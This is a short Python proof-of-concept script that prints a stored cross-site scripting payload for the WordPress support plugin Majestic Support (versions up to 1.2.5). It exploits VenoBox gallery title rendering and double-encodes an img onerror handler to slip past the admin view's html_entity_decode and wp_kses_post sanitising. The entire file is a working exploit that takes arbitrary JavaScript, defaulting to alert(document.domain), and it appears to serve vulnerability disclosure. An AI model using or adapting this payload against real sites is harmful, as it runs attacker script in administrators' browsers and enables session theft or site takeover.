#!/usr/bin/env python3
"""Print the Majestic Support (<= 1.2.5) VenoBox gallery-title XSS reply payload.

Usage: python3 make_payload.py <replyid> [js]

The href must be a loadable image: VenoBox writes the caption only after the
image "load" event, so href="#" never triggers it. Any image URL works.

<replyid> is the ID of a reply that carries an image attachment; the plugin renders
its View link as data-gall="gallery-<replyid>". The output is pasted as the body of
another reply. This script only prints text; it sends nothing.
"""
import html
import sys


def build(reply_id: str, js: str, img: str = "/wp-includes/images/w-logo-blue.png") -> str:
    if not reply_id.isdigit():
        raise SystemExit("replyid must be numeric")
    inner = f"<img src=x onerror={js}>"
    # Double-encode: the admin view runs html_entity_decode() before wp_kses_post().
    title = html.escape(html.escape(inner, quote=False), quote=False)
    title = title.replace('"', "&quot;")
    return (
        f'<a class="vbox-item" data-gall="gallery-{reply_id}" '
        f'data-titleattr="title" href="{img}" title="{title}">ref</a>'
    )


if __name__ == "__main__":
    if len(sys.argv) < 2:
        raise SystemExit(__doc__)
    js = sys.argv[2] if len(sys.argv) > 2 else "alert(document.domain)"
    print(build(sys.argv[1], js))
